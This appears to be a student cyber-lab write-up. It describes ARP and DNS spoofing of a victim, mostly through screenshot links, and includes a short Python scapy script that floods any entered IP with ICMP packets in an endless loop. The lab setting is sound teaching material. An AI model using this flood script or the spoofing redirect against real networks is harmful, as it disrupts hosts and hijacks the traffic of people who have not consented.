# Implementation of Arpspoof tool and Splunk SIEM Tool with cracking password
## Use the arpspoof tool to perform the following attacks [10 Marks]
### a. Use ARP packets to perform the DNS spoofing attack. Whatever the website the user types, it should navigate to http://testphp.vulnweb.com/login.php as a part of the attack.

```victim```

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/e1833061-afd9-46f7-a107-a0d54f4c52f0)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/70bac4d0-3157-4115-a32f-f865dca42557)

Kali default gateway

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/2f745685-e631-4925-9b3c-85657e52a665)

Arp Spoof Started

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/5bf90c38-18b1-4bed-b861-e91ae2b55725)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/caaffb1b-9ccd-4cd7-9167-ac67c3a4adf0)

Dns Spoof Host

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/eeb32b67-08a5-431f-8c68-21933fccec97)

### b. Use ICMP Packets to perform only DDOS attacks over the victim.

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/2841ce9f-f3b8-4a91-a163-f31e863d5abf)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/4b3c1ac8-48dd-44e5-a5e2-9eba06cdb97d)

```
from scapy.all import *

# Function to send ICMP packets
def send_icmp_packet(dst_ip):
    icmp_packet = IP(dst=dst_ip)/ICMP()
    send(icmp_packet, loop=True, verbose=False)

# Main function
def main():
    target_ip = input("Enter the target IP address: ")
    while True:
        send_icmp_packet(target_ip)

if __name__ == "__main__":
    main()
```




